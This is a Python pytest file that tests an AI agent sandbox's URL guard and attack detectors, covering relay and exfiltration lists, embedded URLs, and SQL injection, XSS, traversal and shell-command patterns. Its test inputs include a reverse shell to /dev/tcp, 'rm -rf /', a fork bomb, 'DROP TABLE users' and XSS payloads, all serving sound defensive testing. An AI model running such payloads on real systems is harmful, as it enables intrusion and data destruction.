"""Split out of test_agent_sandbox_contracts.py: test_agent_sandbox_contracts_15_url_guard."""
import argparse  # noqa: F401
import base64  # noqa: F401
import gzip  # noqa: F401
import ipaddress  # noqa: F401
import json  # noqa: F401
import os  # noqa: F401
import pytest  # noqa: F401
import stat  # noqa: F401
import subprocess  # noqa: F401
import zlib  # noqa: F401
from pathlib import Path  # noqa: F401
from test_agent_sandbox_contracts import (  # noqa: F401
    isolated_host, one_claude_account, rt, s, scenario,
)
from test_agent_sandbox_contracts_05_workspaces_trusted_without import (  # noqa: F401
    needs_openssl,
)


# --- the URL guard (proxy requests, URLs in requests, relays, exfiltration services; tests/test_url_guard.py) ---

def test_decide_best(scenario):
    decided = {"relays@a.example.org": "allow", "relays@b.a.example.org": "deny", "relays": "ask"}
    if scenario == "happy":
        assert rt.decide_best(decided, "relays", "x.b.a.example.org") == "b.a.example.org"
        assert rt.decide_best(decided, "relays", "c.a.example.org") == "a.example.org"
    elif scenario == "sad":
        assert rt.decide_best(decided, "relays", "example.org") is None and rt.decide_best({}, "relays", "a") is None
    else:  # the plain kind names no host; another kind's host is no match; an address only itself
        assert rt.decide_best(decided, "exfil", "a.example.org") is None
        assert rt.decide_best({"exfil@192.0.2.1": "allow"}, "exfil", "x.192.0.2.1") is None


def test_guard_scope(scenario):
    if scenario == "happy":
        decided = {"proxy-requests@a.example.org": "allow-inner", "test-actions": "all"}
        assert rt.guard_scope(decided, "proxy-requests", "a.example.org") == ("proxy-requests@a.example.org", "allow-inner")
        assert rt.guard_scope(decided, "relays", "z.example.org") == ("test-actions", "allow")
    elif scenario == "sad":
        assert rt.guard_scope({}, "exfil", "a.example.org") == ("exfil", "deny")
        assert rt.guard_scope({"test-actions": "xss"}, "relays", "a.example.org") == ("relays", "deny")
    else:  # a host's "none" ends a run-wide set; no host asked about: the run-wide decisions
        decided = {"test-actions": "all", "test-actions@a.example.org": "none", "embedded-urls": "block"}
        assert rt.guard_scope(decided, "embedded-urls", "a.example.org") == ("test-actions@a.example.org", "default")
        assert rt.guard_scope(decided, "embedded-urls") == ("embedded-urls", "block")


def test_test_actions_spec(scenario):
    if scenario == "happy":
        assert rt.test_actions_spec("all") == rt.TEST_ACTION_ALL and rt.test_actions_spec("none") == ()
        assert rt.test_actions_spec("ssrf,relays,ssrf") == ("ssrf", "relays")
    elif scenario == "sad":
        for bad in ("", "nothing", "ssrf,", None, 4, "all,ssrf"):
            with pytest.raises(ValueError):
                rt.test_actions_spec(bad)
    else:  # the attack patterns are known as actions (none is left without detection); naming the destructive ones is allowed
        assert rt.TEST_ACTION_FUTURE == ()
        assert rt.test_actions_spec("xss,sqli,destructive-sql") == ("xss", "sqli", "destructive-sql")


def test_decide_value_ok(scenario):
    if scenario == "happy":
        assert rt.decide_value_ok("proxy-requests", "allow-inner") and rt.decide_value_ok("exfil", "allow-oob")
        assert rt.decide_value_ok("pushes", "ask") and rt.decide_value_ok("test-actions", "ssrf,relays")
    elif scenario == "sad":
        assert not rt.decide_value_ok("relays", "allow-inner") and not rt.decide_value_ok("pushes", "report")
        assert not rt.decide_value_ok("embedded-urls", "deny") and not rt.decide_value_ok("exfil", None)
    else:
        assert not rt.decide_value_ok("test-actions", "all,ssrf") and rt.decide_value_ok("test-actions", "none")


def test_decide_values(scenario):
    if scenario == "happy":
        assert rt.decide_values("proxy-requests") == ("deny", "ask", "allow-inner", "allow")
    elif scenario == "sad":
        assert rt.decide_values("pushes") == rt.DECIDE_VALUES and rt.decide_values("nothing") == rt.DECIDE_VALUES
    else:
        assert rt.decide_values("test-actions")[0] == "all"


def test_decide_lax(scenario):
    if scenario == "happy":
        assert rt.decide_lax("exfil", "allow") and rt.decide_lax("pushes", "allow") and rt.decide_lax("embedded-urls", "report")
    elif scenario == "sad":
        assert not rt.decide_lax("exfil", "deny") and not rt.decide_lax("pushes", "deny") and \
            not rt.decide_lax("embedded-urls", "block") and not rt.decide_lax("relays", "deny")
    else:
        assert rt.decide_lax("test-actions", "all") and not rt.decide_lax("test-actions", "none") and \
            not rt.decide_lax("test-actions", "bogus") and rt.decide_lax("relays", "ask")


def test_decide_forbidden(scenario):
    if scenario == "happy":
        assert rt.decide_forbidden(["exfil"], "exfil@a.example.org", "allow") == "exfil"
        assert rt.decide_forbidden(["test-actions"], "test-actions", "ssrf") == "test-actions"
    elif scenario == "sad":
        assert rt.decide_forbidden(["exfil"], "exfil", "deny") is None and rt.decide_forbidden([], "exfil", "allow") is None
        assert rt.decide_forbidden(["exfil"], "bogus", "allow") is None
    else:  # a set that names a held-back kind; one of actions without detection
        assert rt.decide_forbidden(["relays"], "test-actions", "all") == "relays"
        assert rt.decide_forbidden(["relays"], "test-actions", "xss") is None


def test_test_action_value(scenario):
    if scenario == "happy":
        assert rt.test_action_value(("ssrf",), "embedded-urls") == "allow"
        assert rt.test_action_value(("proxy-requests",), "proxy-requests") == "allow-inner"
        assert rt.test_action_value(("oob-callback",), "exfil") == "allow-oob"
    elif scenario == "sad":
        assert rt.test_action_value(("ssrf",), "relays") is None and rt.test_action_value((), "exfil") is None
    else:  # exfil as a whole beats its callback group
        assert rt.test_action_value(("oob-callback", "exfil"), "exfil") == "allow"


def test_guard_entries(scenario):
    good = {"host": "a.example.org", "source": "https://example.org/a", "path": "/save"}
    if scenario == "happy":
        assert rt.guard_entries([good, {"domain": "b.example.org", "source": "x", "category": "tunnel"}])[0]["path"] == "/save"
    elif scenario == "sad":
        for bad in ({"host": "A.example.org", "source": "x"}, {"host": "a.example.org"}, {"host": "a.example.org", "domain":
                    "a.example.org", "source": "x"}, {"host": "a.example.org", "source": "x", "category": "nope"},
                    {"host": "a.example.org", "source": "x", "path": "save"}, {"host": "a", "source": "x", "extra": 1}, "a", None):
            with pytest.raises(ValueError):
                rt.guard_entries([bad])
        with pytest.raises(ValueError):
            rt.guard_entries("not a list")
    else:
        assert rt.guard_entries([]) == []


def test_proxy_request_of(scenario):
    if scenario == "happy":
        found = rt.proxy_request_of("GET", "http://192.0.2.1:3128/x", "example.org")
        assert (found["kind"], found["host"], found["port"]) == ("absolute", "192.0.2.1", 3128)
        assert rt.proxy_request_of("CONNECT", "example.net:443", "example.org")["host"] == "example.net"
    elif scenario == "sad":
        assert rt.proxy_request_of("GET", "/p?u=http://example.net/", "example.org") is None
        assert rt.proxy_request_of("GET", "*", "example.org") is None
    else:  # the server's own URL; a port that is none; CONNECT without a port
        assert rt.proxy_request_of("GET", "https://example.org/a", "example.org") == {"kind": "same", "path": "/a"}
        # (the port the connection goes to, when given: the server itself is that port of it - review 0.2.80 a)
        assert rt.proxy_request_of("GET", "https://example.org/a", "example.org", 443) == {"kind": "same", "path": "/a"}
        assert rt.proxy_request_of("GET", "https://example.org:8443/a", "example.org", 443)["kind"] == "absolute"
        assert rt.proxy_request_of("GET", "http://example.org/a", "example.org", 443)["port"] == 80
        assert rt.proxy_request_of("GET", "https://u@example.org/a", "example.org", 443)["kind"] == "absolute"
        assert rt.proxy_request_of("GET", "http://x.example.net:99999/", "example.org")["host"] is None
        assert rt.proxy_request_of("CONNECT", "example.net", "example.org")["port"] is None


def test_embed_unescaped(scenario):
    if scenario == "happy":
        assert rt.embed_unescaped("http:\\/\\/a.example.org\\/x") == "http://a.example.org/x"
    elif scenario == "sad":
        assert rt.embed_unescaped("plain http://a.example.org") == "plain http://a.example.org"
    else:
        assert rt.embed_unescaped("\\u0068ttp") == "http" and rt.embed_unescaped("\\u00zz") == "\\u00zz"


def test_embed_printable(scenario):
    if scenario == "happy":
        assert rt.embed_printable(b"http://a.example.org") == "http://a.example.org"
    elif scenario == "sad":
        assert rt.embed_printable(b"\x00\x01\x02\xff" * 10) is None and rt.embed_printable(b"") is None
    else:
        assert rt.embed_printable(b"line\r\nbreak\t") == "line\r\nbreak\t"


def test_embed_forms(scenario):
    if scenario == "happy":
        url = "http://a.example.org/x"
        names = [name for name, _ in rt.embed_forms(base64.b64encode(url.encode()).decode())]
        assert "base64" in names
        assert ("hex", url) in rt.embed_forms(url.encode().hex())
        assert [name for name, _ in rt.embed_forms("http%253A%252F%252Fa")][-1] == "percent-2"
    elif scenario == "sad":
        assert rt.embed_forms("nothing to see") == [("", "nothing to see")]
    else:  # a base64 run that is no text; a run that is not valid base64
        assert rt.embed_forms(base64.b64encode(bytes(range(200))).decode())[0][0] == ""
        assert rt.embed_forms("A" * 21 + "!")[0][0] == ""


def test_embed_urls_in(scenario):
    found = []
    if scenario == "happy":
        rt.embed_urls_in("go http://a.example.org:8080/x?y=1.", "query", found, [1000], param="u")
        assert found[0]["host"] == "a.example.org" and found[0]["port"] == 8080 and found[0]["param"] == "u"
        assert found[0]["url"].endswith("y=1")
    elif scenario == "sad":
        rt.embed_urls_in("no url here, only file:///etc/passwd", "body", found, [1000])
        rt.embed_urls_in("http://a.example.org/", "body", found, [0])
        assert found == []
    else:  # the same host twice in one place counts once; the budget is spent
        budget = [100]
        rt.embed_urls_in("http://a.example.org/a http://a.example.org/b", "body", found, budget)
        assert len(found) == 1 and budget[0] < 100


def test_embedded_urls(scenario):
    if scenario == "happy":
        assert rt.embedded_urls("/p?u=http://a.example.org/", [])[0]["host"] == "a.example.org"
    elif scenario == "sad":
        assert rt.embedded_urls("/p?=x://", [("User-Agent", "http://ua.example.org/")]) == []
    else:  # an IPv6 URL, a bad port
        assert rt.embedded_urls("/p?u=http://[2001:db8::1]/x", [])[0]["host"] == "2001:db8::1"
        assert rt.embedded_urls("/p?u=http://a.example.org:99999/", []) == []


def test_embedded_why(scenario):
    findings = [{"host": "a.example.org", "where": "query", "encoding": "base64"}]
    if scenario == "happy":
        text = rt.embedded_why(findings, "x.example.org")
        assert text.startswith("embedded URL refused") and "a.example.org" in text and "base64" in text
    elif scenario == "sad":
        assert rt.embedded_why(findings, "x.example.org", ask=True).startswith("embedded URL asked about")
    else:
        assert "(and 1 more)" in rt.embedded_why(findings * 2, "x.example.org")


def test_guard_unblock(scenario):
    if scenario == "happy":
        text = rt.guard_unblock("relays", "r.example.org", "allow")
        assert "--decide relays@r.example.org=allow" in text and "approvals kinds RUN relays@r.example.org=allow" in text
    elif scenario == "sad":
        assert "--decide exfil=allow" in rt.guard_unblock("exfil", None, "allow")
    else:
        assert "Security test allowances" in rt.guard_unblock("proxy-requests", "h", "allow-inner")


def test_exfil_reason(scenario):
    if scenario == "happy":
        text = rt.exfil_reason("w.example.org", {"category": "paste"}, False)
        assert text.startswith("exfiltration service refused") and "a paste site" in text and "exfil@w.example.org=allow" in text
    elif scenario == "sad":
        assert "exfil@w.example.org=allow-oob" in rt.exfil_reason("w.example.org", {"category": "oob-callback"})
    else:
        assert rt.exfil_reason("w.example.org", {}, True).startswith("exfiltration service asked about")


def test_relay_reason(scenario):
    if scenario == "happy":
        text = rt.relay_reason("r.example.org", {"kind": "reader"})
        assert text.startswith("relay service refused") and "reader" in text and "relays@r.example.org=allow" in text
    elif scenario == "sad":
        assert rt.relay_reason("r.example.org", {}, True).startswith("relay service asked about")
    else:
        assert "a relay" in rt.relay_reason("r.example.org", {"kind": None})


class GuardServer:
    """What embedded_request asks of the proxy: the decision, whether a host is allowed, the question."""

    def __init__(self, value="default", allowed=(), strict=False, provider=False, asker=None):
        self.value, self.allowed, self.strict, self.provider, self.answer = value, set(allowed), strict, provider, asker
        self.asker, self.asked = object(), []  # (the proxy has one that asks)

    def guard_value(self, kind, host):
        return (f"{kind}@{host}", self.value)

    def url_allowed(self, host, port=None, scheme="https"):
        return host in self.allowed

    def guard_settings(self):
        return {"strict": self.strict}

    def provider_request(self, *args):
        return self.provider

    def guard_ask(self, *args, **kwargs):
        self.asked.append(args)
        return self.answer({}) if self.answer else {"decision": "deny", "scope": "once", "reason": "answered"}


def test_embedded_request(scenario):
    def run(server, target="/p?u=http://a.example.org/x", headers=(), body=None):
        entry = {"url": "https://x.example.org" + target}
        parts = iter([(b"x", b"x")] if body is None else [(body, body)])
        result = rt.embedded_request(server, {}, target, list(headers), parts, entry, {}, "x.example.org", "POST",
                                     "x.example.org", "/p", None, "https", 443)
        return entry, list(result)
    if scenario == "happy":
        entry, parts = run(GuardServer(allowed={"a.example.org"}))  # an allowed host: recorded, passes, body unchanged
        assert entry["embedded_urls"]["found"][0]["allowed"] is True and parts == [(b"x", b"x")]
        entry, _ = run(GuardServer("report"))
        assert entry["embedded_urls"]["found"][0]["host"] == "a.example.org"
    elif scenario == "sad":
        with pytest.raises(rt.GuardRefused) as caught:
            run(GuardServer("block"))
        assert caught.value.rule == "embedded-url" and "embedded-urls@x.example.org=allow" in caught.value.reason
        server = GuardServer("ask")
        with pytest.raises(rt.GuardRefused):
            run(server)
        assert server.asked
        with pytest.raises(rt.GuardRefused):
            run(GuardServer("default", strict=True))
    else:  # allowed or provider: nothing looked at; a URL to the server itself; a harmless parameter to an allowed host
        assert run(GuardServer("allow"))[0].get("embedded_urls") is None
        assert run(GuardServer("block", provider=True))[0].get("embedded_urls") is None
        assert run(GuardServer("block"), "/p?u=http://x.example.org/y")[0].get("embedded_urls") is None
        assert run(GuardServer("block", allowed={"a.example.org"}), "/p?redirect_uri=http://a.example.org/cb")[0].get(
            "embedded_urls") is None
        server = GuardServer("ask", asker=lambda details: {"decision": "allow", "scope": "run", "reason": "answered"})
        assert run(server)[1]


def test_guard_refusal(scenario):
    class Out:
        def __init__(self):
            self.sent, self.logged = b"", []

        def sendall(self, data):
            self.sent += data

        def send(self, data):
            self.sent += data
            return len(data)

    class Log:
        def __init__(self):
            self.records = []

        def log(self, record):
            self.records.append(record)
    client, server = Out(), Log()
    refused = rt.GuardRefused("relay service refused: r.example.org", "relay", relay={"host": "r.example.org"})
    if scenario == "happy":
        rt.guard_refusal(server, client, refused, {"url": "u", "token_added": True}, [("Host", "r.example.org")])
        assert client.sent.startswith(b"HTTP/1.1 403") and b"relay service refused" in client.sent
        record = server.records[0]
        assert record["rule"] == "relay" and record["ruleset"] == "url-guard" and record["decision"] == "deny"
        assert record["relay"] == {"host": "r.example.org"} and "token_added" not in record
    elif scenario == "sad":
        client.sendall = lambda data: (_ for _ in ()).throw(OSError("closed"))  # the agent is gone: still logged
        rt.guard_refusal(server, client, refused, {})
        assert server.records
    else:  # a refusal of another status; no headers
        rt.guard_refusal(server, client, refused, {}, status=400)
        assert client.sent.startswith(b"HTTP/1.1 400") and "request" not in server.records[0]


def test_guard_list(scenario):
    s._guard_lists.clear()
    if scenario == "happy":
        relays, exfil = s.guard_list("relays"), s.guard_list("exfil")
        assert len(relays) >= 20 and len(exfil) >= 60
        assert {entry["category"] for entry in exfil} == set(rt.EXFIL_CATEGORIES)
        assert all(entry["source"].startswith("http") for entry in relays + exfil)
    elif scenario == "sad":
        with pytest.raises(KeyError):
            s.guard_list("nothing")
    else:  # read once
        assert s.guard_list("relays") is s.guard_list("relays")


def test_url_guard_config(scenario):
    a = s.parse_args(["claude", "--allow-host", "api.example.org", "--allow-host", "*.cdn.example.org"])
    if scenario == "happy":
        found = s.url_guard_config(a, {"pinned.example.org": ["192.0.2.1"]})
        assert found["names"] == ["api.example.org", "pinned.example.org"] and found["wildcards"] == ["*.cdn.example.org"]
        assert found["relays"] and found["exfil"] and found["strict"] is False
    elif scenario == "sad":
        a.mode = "high"
        assert s.url_guard_config(a, {})["strict"] is True
    else:
        a.mode = "normal"
        assert s.url_guard_config(s.parse_args(["claude"]), {})["names"] == []


# -- the attack patterns of the test actions (xss, sqli, ... destructive-sql) --

def test_attack_sql(scenario):
    if scenario == "happy":
        assert rt.attack_sql("DROP/**/TABLE\tx") == "DROP TABLE x"
        assert rt.attack_sql("/*!50000DROP*/ TABLE x") == " DROP TABLE x"
    elif scenario == "sad":
        assert rt.attack_sql("plain text") == "plain text" and rt.attack_sql("") == ""
    else:  # an unterminated comment stays; a NUL and a no-break space are spaces
        assert rt.attack_sql("a /* b") == "a /* b" and rt.attack_sql("a\x00b\xa0c") == "a b c"


def test_attack_sqli(scenario):
    if scenario == "happy":
        assert {label for label, _, _ in rt.attack_sqli("1' UNION SELECT 1--")} >= {"union-select"}
        assert [label for label, _, _ in rt.attack_sqli("' OR 1=1")] == ["tautology"]
    elif scenario == "sad":
        assert rt.attack_sqli("select the best option") == [] and rt.attack_sqli("") == []
    else:  # a destructive statement is no read-only injection; a sleep in prose is none
        assert rt.attack_sqli("; DROP TABLE users") == [] and rt.attack_sqli("I need to sleep (8 hours)") == []


def test_attack_destructive_sql(scenario):
    if scenario == "happy":
        assert [label for label, _, _ in rt.attack_destructive_sql("x; DROP TABLE users")] == ["drop"]
        assert [label for label, _, _ in rt.attack_destructive_sql("UPDATE t SET a=1 WHERE b=2")] == ["update-with-where"]
    elif scenario == "sad":
        assert rt.attack_destructive_sql("delete from the list") == [] and rt.attack_destructive_sql("select 1") == []
    else:  # the where of another statement does not count; a bare shutdown is a word
        assert [label for label, _, _ in rt.attack_destructive_sql("UPDATE t SET a=1; SELECT 1 WHERE x")] == ["update"]
        assert rt.attack_destructive_sql("shutdown") == []


def test_attack_xss(scenario):
    if scenario == "happy":
        assert [label for label, _, _ in rt.attack_xss("<script>alert(1)</script>")][0] == "script-tag"
        assert "svg-onload" in [label for label, _, _ in rt.attack_xss("<svg onload=alert(1)>")]
    elif scenario == "sad":
        assert rt.attack_xss("<b>bold</b> and I like scripting") == [] and rt.attack_xss("") == []
    else:  # svg with a handler is one finding (not the generic handler too)
        labels = [label for label, _, _ in rt.attack_xss("<svg/onload=alert(1)>")]
        assert "svg-onload" in labels and "event-handler" not in labels


def test_attack_traversal(scenario):
    if scenario == "happy":
        assert [label for label, _, _ in rt.attack_traversal("../../etc/passwd")] == ["dot-dot", "sensitive-file"]
        assert [label for label, _, _ in rt.attack_traversal("a\x00b")] == ["null-byte"]
    elif scenario == "sad":
        assert rt.attack_traversal("Loading.../done") == [] and rt.attack_traversal("/usr/local/bin") == []
    else:  # the backslash spelling and the tomcat one
        assert rt.attack_traversal("..\\..\\win.ini")[0][0] == "dot-dot" and rt.attack_traversal("..;/x")[0][0] == "dot-dot"


def test_attack_commands(scenario):
    if scenario == "happy":
        assert [label for label, _, _ in rt.attack_commands("127.0.0.1; id")] == ["separator-command"]
        assert [label for label, _, _ in rt.attack_commands("x; rm -rf /")] == ["destructive-commands"]
    elif scenario == "sad":
        assert rt.attack_commands("a=1;id=2") == [] and rt.attack_commands("| id | name |") == []
    else:  # a reverse shell, shell evasion, a fork bomb
        assert rt.attack_commands("bash -i >& /dev/tcp/192.0.2.1/9")[0][0] == "reverse-shell"
        assert rt.attack_commands("${IFS}cat")[0][0] == "shell-evasion"
        assert rt.attack_commands(":(){ :|:& };:")[0][0] == "destructive-commands"


def test_attack_http(scenario):
    if scenario == "happy":
        assert rt.attack_http("DELETE", "/x", []) == [("delete", "method")]
        assert rt.attack_http("POST", "/api/users/5/delete", []) == [("post-paths", "path")]
    elif scenario == "sad":
        assert rt.attack_http("GET", "/x", []) == [] and rt.attack_http("POST", "/dropdown", []) == []
    else:  # an override, and the small list of delete words can be left out
        assert rt.attack_http("POST", "/x", [("X-HTTP-Method-Override", "PATCH")]) == [
            ("patch", "header x-http-method-override")]
        assert rt.attack_http("POST", "/remove-item", [], post_paths=False) == []


def test_attack_unquote(scenario):
    if scenario == "happy":
        assert rt.attack_unquote("%2e%2e%2fx") == "../x" and rt.attack_unquote("..%c0%afx") == "../x"
    elif scenario == "sad":
        assert rt.attack_unquote("plain") == "plain" and rt.attack_unquote("") == ""
    else:  # a broken escape stays, bytes that are no UTF-8 become a replacement character
        assert rt.attack_unquote("%zz") == "%zz" and rt.attack_unquote("%ff") == "�"


def test_attack_unescaped(scenario):
    if scenario == "happy":
        assert rt.attack_unescaped("\\u003cb\\x3e&lt;&#60;&#x3c;%u003c") == "<b><<<<"
    elif scenario == "sad":
        assert rt.attack_unescaped("plain") == "plain" and rt.attack_unescaped("a & b") == "a & b"
    else:  # an entity without its semicolon; a number out of range is dropped
        assert rt.attack_unescaped("&lt") == "<" and rt.attack_unescaped("x&#1114112;y") == "xy"


def test_attack_forms(scenario):
    if scenario == "happy":
        names = [name for name, _ in rt.attack_forms(base64.b64encode(b"<script>alert(1)</script>").decode())]
        assert "base64" in names
        assert "percent-2" in [name for name, _ in rt.attack_forms("%253Cx")]
    elif scenario == "sad":
        assert rt.attack_forms("nothing to see") == [("", "nothing to see")]
    else:  # a plus is a space; the number of forms is bounded
        assert ("plus", "a b") in rt.attack_forms("a+b")
        assert len(rt.attack_forms("%25" * 40 + "A" * 3000)) <= rt.ATTACK_FORMS


def test_attack_multipart(scenario):
    body = (b"--B\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.txt\"\r\nContent-Type: text/plain\r\n\r\n"
            b"hi\r\n--B--\r\n")
    if scenario == "happy":
        assert rt.attack_multipart(body, "multipart/form-data; boundary=B") == [("f", "a.txt", "text/plain", b"hi\r\n")]
    elif scenario == "sad":
        assert rt.attack_multipart(body, "multipart/form-data") == [] and rt.attack_multipart(b"", "x; boundary=B") == []
    else:  # a quoted boundary; a part without a head
        assert rt.attack_multipart(body, 'multipart/form-data; boundary="B"')[0][0] == "f"
        assert rt.attack_multipart(b"--B\r\nno head at all\r\n--B--", "multipart/form-data; boundary=B")[0][0] == ""


def test_attack_json_strings(scenario):
    if scenario == "happy":
        assert sorted(rt.attack_json_strings({"ab": ["cd", {"ef": "gh"}]})) == [
            ("ab", "ab"), ("ab", "cd"), ("ef", "ef"), ("ef", "gh")]
    elif scenario == "sad":
        assert rt.attack_json_strings(5) == [] and rt.attack_json_strings({"a": 1, "b": None}) == []
    else:  # bounded in count (the rest is one text), not in depth; a name written twice keeps both values
        assert len(rt.attack_json_strings(["xx"] * 10000)) == rt.ATTACK_STRINGS
        deep = "xx"
        for _ in range(100):
            deep = [deep]
        assert rt.attack_json_strings(deep) == [(None, "xx")]
        assert [string for _, string in rt.attack_json_strings(rt.attack_json('{"k": "first", "k": "last"}'))
                if len(string) > 2] == ["last", "first"]


def test_attack_search(scenario):
    if scenario == "happy":
        found, count, truncated = rt.attack_search("GET", "/?id=1%27%20UNION%20SELECT%201", [], b"", "", {"sqli"})
        assert found[0]["label"] == "union-select" and found[0]["where"] == "query" and count == 1 and truncated is None
    elif scenario == "sad":
        assert rt.attack_search("GET", "/?id=1", [], b"", "", {"sqli"}) == ([], 0, None)
        assert rt.attack_search("GET", "/?id=1%27%20UNION%20SELECT%201", [], b"", "", set()) == ([], 0, None)
    else:  # a binary body is not read, a text one of a type that says nothing is; a delete method is found with no text at all
        assert rt.attack_search("POST", "/", [], b"\x00\x01 1' UNION SELECT 1", "application/octet-stream", {"sqli"})[0] == []
        assert rt.attack_search("POST", "/", [], b"1' UNION SELECT 1", "application/octet-stream", {"sqli"})[0][0]["where"] == "body"
        assert rt.attack_search("DELETE", "/", [], b"", "", {"destructive-http"})[0][0]["label"] == "delete"


def test_attack_sql_forms(scenario):
    if scenario == "happy":
        assert rt.attack_sql_forms("DROP -- c\nTABLE x")[1] == "DROP TABLE x"
        assert rt.attack_sql_forms("EXEC('DR'+'OP TABLE x')")[-1] == "EXEC('DROP TABLE x')"
    elif scenario == "sad":
        assert rt.attack_sql_forms("plain text") == ["plain text"] and rt.attack_sql_forms("") == [""]
    else:  # CHAR(), CHR() and a hex literal are the text they stand for; a hex literal that is no text stays
        assert "'DROP'" in rt.attack_sql_forms("CHAR(68,82,79,80)")[-1] and "'DR'" in rt.attack_sql_forms("chr(68)||chr(82)")[-1]
        assert "'DROP'" in rt.attack_sql_forms("0x44524f50")[-1] and rt.attack_sql_forms("0x00010203") == ["0x00010203"]


def test_attack_shell(scenario):
    if scenario == "happy":
        assert rt.attack_shell("r''m${IFS}-rf") == "rm -rf" and rt.attack_shell("$'\\x72m'") == "rm"
    elif scenario == "sad":
        assert rt.attack_shell("plain words") == "plain words" and rt.attack_shell("") == ""
    else:  # a variable the text sets; an echo; a brace expansion; a line continuation
        assert rt.attack_shell("a=rm;$a x") == "a=rm;rm x" and rt.attack_shell("$(echo rm) x") == "rm x"
        assert rt.attack_shell("{rm,-rf,/}") == "rm -rf /" and rt.attack_shell("r\\\nm") == "rm"


def test_attack_shell_forms(scenario):
    if scenario == "happy":
        assert rt.attack_shell_forms("r''m") == ["r''m", "rm"]
    elif scenario == "sad":
        assert rt.attack_shell_forms("rm") == ["rm"]
    else:
        assert rt.attack_shell_forms("") == [""]


def test_attack_flat_forms(scenario):
    if scenario == "happy":
        assert rt.attack_flat_forms("/etc/./passwd") == ["/etc/./passwd", "/etc/passwd"]
        assert rt.attack_flat_forms("/etc//passwd")[1] == "/etc/passwd"
    elif scenario == "sad":
        assert rt.attack_flat_forms("plain") == ["plain"] and rt.attack_flat_forms("/a/b") == ["/a/b"]
    else:  # U+2215 is a slash to IIS, U+2216 a backslash
        assert rt.attack_flat_forms("..\u2215x")[1] == "../x" and rt.attack_flat_forms("..\u2216x")[1] == "..\\x"


def test_embed_url_matches(scenario):
    if scenario == "happy":
        assert [m.group(2) for m in rt.embed_url_matches("see HTTPS://a.example.org/x and ssh://h")] == ["a.example.org/x", "h"]
    elif scenario == "sad":
        assert list(rt.embed_url_matches("no url: here / or \\ there")) == [] and list(rt.embed_url_matches("")) == []
    else:  # (a scheme another word runs into is none; http:\\host is what a client takes for http://host)
        assert list(rt.embed_url_matches("xhttp://a.b")) == [] and len(list(rt.embed_url_matches("http:\\\\a.b"))) == 1


def test_embed_relative_matches(scenario):
    if scenario == "happy":
        assert [m.group(1) for m in rt.embed_relative_matches('src="//cdn.example.org/x.js"')] == ["cdn.example.org"]
    elif scenario == "sad":
        assert list(rt.embed_relative_matches("a//b and // todo")) == []
    else:  # (at the start of the text, and none for a name without a dot)
        assert len(list(rt.embed_relative_matches("//a.example.org/x"))) == 1 and list(rt.embed_relative_matches("//host/x")) == []


def test_attack_ascii_low(scenario):
    if scenario == "happy":
        assert rt.attack_ascii_low("PHP://Filter") == "php://filter"
    elif scenario == "sad":
        assert rt.attack_ascii_low("f\u0131le:///x") is None  # (a regular expression folds U+0131 to i, lower() does not)
    else:
        assert rt.attack_ascii_low("") == ""


def test_attack_gated(scenario):
    gates = {"dot-dot": ("..",)}
    if scenario == "happy":
        assert rt.attack_gated("a/../b", gates, "dot-dot") is True
    elif scenario == "sad":
        assert rt.attack_gated("a/b", gates, "dot-dot") is False
    else:  # (no gate for the label, or a text that is not ASCII: the pattern runs)
        assert rt.attack_gated("a/b", gates, "other") is True and rt.attack_gated(None, gates, "dot-dot") is True


def test_attack_command_may(scenario):
    if scenario == "happy":
        assert rt.attack_command_may("destructive-commands", "x; rm -rf /", []) is True
        assert rt.attack_command_may("command-substitution", "echo $(id)", []) is True
    elif scenario == "sad":
        assert rt.attack_command_may("destructive-commands", "some ordinary text", []) is False
        assert rt.attack_command_may("reverse-shell", "some ordinary text", []) is False
    else:  # (a label with no gate; a write into a device; the words kept between two labels)
        words = []
        assert rt.attack_command_may("separator-command", "text", words) is True
        assert rt.attack_command_may("destructive-commands", "echo x > /dev/sda", words) is True
        assert words == [{"echo", "x", "dev", "sda"}]


def test_attack_unicode(scenario):
    if scenario == "happy":
        assert rt.attack_unicode("ＤＲＯＰ") == "DROP" and rt.attack_unicode("a\u3002b") == "a.b"
    elif scenario == "sad":
        assert rt.attack_unicode("plain") == "plain" and rt.attack_unicode("") == ""
    else:  # the soft hyphen and the zero-width joiners go
        assert rt.attack_unicode("a\u00ad\u200bb") == "ab"


def test_attack_runs(scenario):
    if scenario == "happy":
        assert rt.attack_runs("x " + base64.b64encode(b"DROP TABLE x").decode()) == ("DROP TABLE x", "")
        assert rt.attack_runs(b"DROP TABLE x".hex()) == ("", "DROP TABLE x")
    elif scenario == "sad":
        assert rt.attack_runs("nothing to decode here") == ("", "") and rt.attack_runs("") == ("", "")
    else:  # every run decoded and joined: a decoy in front pushes none out
        decoys = " ".join(base64.b64encode(b"decoy number %d" % i).decode() for i in range(50))
        assert rt.attack_runs(decoys + " " + base64.b64encode(b"DROP TABLE x").decode())[0].endswith("DROP TABLE x")


def test_attack_json(scenario):
    if scenario == "happy":
        assert rt.attack_json('{"a": 1, "a": 2}') == [("a", 1), ("a", 2)]
        assert isinstance(rt.attack_json('{"a": 1}'), rt.AttackPairs)
    elif scenario == "sad":
        assert rt.attack_json("not json") is None and rt.attack_json("") is None
    else:  # nested past what Python reads: none
        assert rt.attack_json("[" * 100000 + "]" * 100000) is None


def test_attack_fields(scenario):
    if scenario == "happy":
        assert rt.attack_fields("application/x-www-form-urlencoded", b"_method=DELETE&a=1") == [("_method", "DELETE")]
        assert rt.attack_fields("application/json", b'{"_method": "PUT", "x": "y"}') == [("_method", "PUT")]
    elif scenario == "sad":
        assert rt.attack_fields("text/plain", b"nothing here") == [] and rt.attack_fields("", b"") == []
    else:  # an action parameter counts too; the name in any case; a name written twice gives both
        assert rt.attack_fields("text/plain", b"Action=remove") == [("action", "remove")]
        assert [value for _, value in rt.attack_fields("application/json", b'{"_method": "POST", "_method": "DELETE"}')] == [
            "POST", "DELETE"]


def test_body_unpacked(scenario):
    packed = [("Content-Encoding", "gzip")]
    if scenario == "happy":
        assert rt.body_unpacked(gzip.compress(b"hello"), packed) == b"hello"
        assert rt.body_unpacked(zlib.compress(b"hello"), [("content-encoding", "deflate")]) == b"hello"
    elif scenario == "sad":
        assert rt.body_unpacked(b"hello", []) == b"hello" and rt.body_unpacked(b"", packed) == b""
        assert rt.body_unpacked(b"hello", [("Content-Encoding", "identity")]) == b"hello"
    else:  # not gzip, br, a bomb, too many layers
        assert rt.body_unpacked(b"hello", packed) == b"hello" and rt.body_unpacked(b"x", [("Content-Encoding", "br")]) == b"x"
        assert len(rt.body_unpacked(gzip.compress(b"\0" * 5_000_000, 1), packed)) <= rt.BODY_UNPACK_LIMIT
